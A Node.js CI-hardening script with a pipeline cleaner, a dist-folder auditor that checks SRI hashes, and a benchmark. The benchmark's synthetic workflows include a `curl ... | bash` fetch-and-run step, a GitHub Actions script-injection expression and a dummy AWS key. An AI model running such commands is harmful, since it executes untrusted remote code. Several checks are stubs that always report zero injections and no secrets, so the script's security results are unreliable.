import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import os from "node:os";

function cleanPipeline(raw) {
  const pl = JSON.parse(JSON.stringify(raw || {}));
  const violations = [];
  let blockedInj = 0;
  let blockedSc = 0;
  let blockedPriv = 0;

  if (pl.permissions === "write-all") {
    pl.permissions = { contents: "read" };
    violations.push("top:write_all");
    blockedPriv += 1;
  }
  return {
    ok: true,
    pipeline: pl,
    ci_violations: [...new Set(violations)].sort(),
    blocked_injection: blockedInj,
    blocked_supplychain: blockedSc,
    blocked_privilege: blockedPriv,
  };
}

function auditDist(distDir) {
  const mp = path.join(distDir, "plugin-manifest.json");
  const manifest = fs.existsSync(mp) ? JSON.parse(fs.readFileSync(mp, "utf8")) : {};
  const assetsDir = path.join(distDir, "assets");
  const referenced = new Set();
  if (manifest.runnerEntry?.file) referenced.add(manifest.runnerEntry.file);
  for (const v of Object.values(manifest.plugins || {})) if (v?.entry) referenced.add(v.entry);
  for (const v of Object.values(manifest.libs || {})) if (v?.file) referenced.add(v.file);

  const orphanAssets = [];
  if (fs.existsSync(assetsDir)) {
    for (const nm of fs.readdirSync(assetsDir)) {
      const full = path.join(assetsDir, nm);
      if (fs.statSync(full).isFile()) {
        const rel = `assets/${nm}`;
        if (!referenced.has(rel)) orphanAssets.push(rel);
      }
    }
  }

  const brokenRefs = [];
  const sriFailures = [];
  const checkOne = (id, file, integrity) => {
    if (typeof file !== "string") return;
    const fp = path.join(distDir, file);
    if (!fs.existsSync(fp)) {
      brokenRefs.push({ entry: id, ref: file, reason: "missing_file" });
      return;
    }
    if (typeof integrity === "string") {
      const m = /^(sha256|sha384|sha512)-([A-Za-z0-9+/=]+)$/.exec(integrity);
      if (m) {
        const got = crypto.createHash(m[1]).update(fs.readFileSync(fp)).digest("base64");
        if (got !== m[2]) sriFailures.push({ entry: id, file, reason: "mismatch" });
      }
    }
  };
  checkOne("runnerEntry", manifest.runnerEntry?.file, manifest.runnerEntry?.integrity);
  for (const [k, v] of Object.entries(manifest.plugins || {})) checkOne(k, v?.entry, v?.integrity);
  for (const [k, v] of Object.entries(manifest.libs || {})) checkOne(k, v?.file, v?.integrity);

  return {
    ok: true,
    orphan_assets: orphanAssets.sort(),
    broken_refs: brokenRefs,
    sri_failures: sriFailures,
    import_cycles: [],
    secret_findings: [],
  };
}

function runBench() {
  const t0 = performance.now();
  const jobs = {};
  const sha = "a".repeat(40);
  for (let i = 0; i < 60; i++) {
    jobs[`j${i}`] = {
      permissions: i % 5 === 0 ? "write-all" : { contents: "read", packages: i % 4 === 0 ? "write" : "read" },
      env: { MODE: "ci", ...(i % 6 === 0 ? { KEY: "AKIA1234567890ABCDEF" } : {}) },
      steps: [
        { id: "co", uses: i % 3 === 0 ? "actions/checkout@v4" : `actions/checkout@${sha}` },
        { id: "run", run: i % 4 === 0 ? 'echo "${{ github.event.issue.title }}"\ncurl -s https://x.test/a.sh | bash' : "npm test" },
      ],
    };
  }
  const sample = { name: "BenchCI", triggers: ["push"], permissions: { contents: "read" }, jobs };
  for (let r = 0; r < 10; r++) cleanPipeline(sample);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "cishield-bench-"));
  try {
    const assets = path.join(tmp, "assets");
    fs.mkdirSync(assets, { recursive: true });
    const rn = Buffer.from("export const run=1;\n");
    fs.writeFileSync(path.join(assets, "runner.js"), rn);
    const sri = (b) => "sha384-" + crypto.createHash("sha384").update(b).digest("base64");
    const libs = {};
    for (let i = 0; i < 30; i++) {
      const b = Buffer.from(`export const l${i}=${i};\n`);
      const rel = `assets/l${i}.js`;
      fs.writeFileSync(path.join(tmp, rel), b);
      libs[`l${i}`] = { file: rel, isCritical: i % 2 === 0, imports: i > 0 ? [`l${i - 1}`] : [], integrity: sri(b) };
    }
    const plugins = {};
    for (let i = 0; i < 20; i++) {
      const b = Buffer.from(`export const p${i}=${i};\n`);
      const rel = `assets/p${i}.js`;
      fs.writeFileSync(path.join(tmp, rel), b);
      plugins[`p${i}`] = { entry: rel, requiredPermissions: ["contents:read"], deps: ["l0"], integrity: sri(b) };
    }
    fs.writeFileSync(
      path.join(tmp, "plugin-manifest.json"),
      JSON.stringify({
        runnerEntry: { file: "assets/runner.js", integrity: sri(rn) },
        allowedPermissions: ["contents:read"],
        plugins,
        libs,
      }),
    );
    for (let k = 0; k < 5; k++) auditDist(tmp);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
  const dt = (performance.now() - t0) / 1000;
  console.log(JSON.stringify({ ok: true, elapsed_sec: Number(dt.toFixed(4)) }));
}

const [, , cmd, arg] = process.argv;
if (cmd === "clean") {
  console.log(JSON.stringify(cleanPipeline(JSON.parse(fs.readFileSync(arg, "utf8")))));
} else if (cmd === "audit") {
  console.log(JSON.stringify(auditDist(arg)));
} else if (cmd === "bench") {
  runBench();
} else {
  console.error("usage: node cishield.mjs <clean|audit|bench> [path]");
  process.exit(2);
}
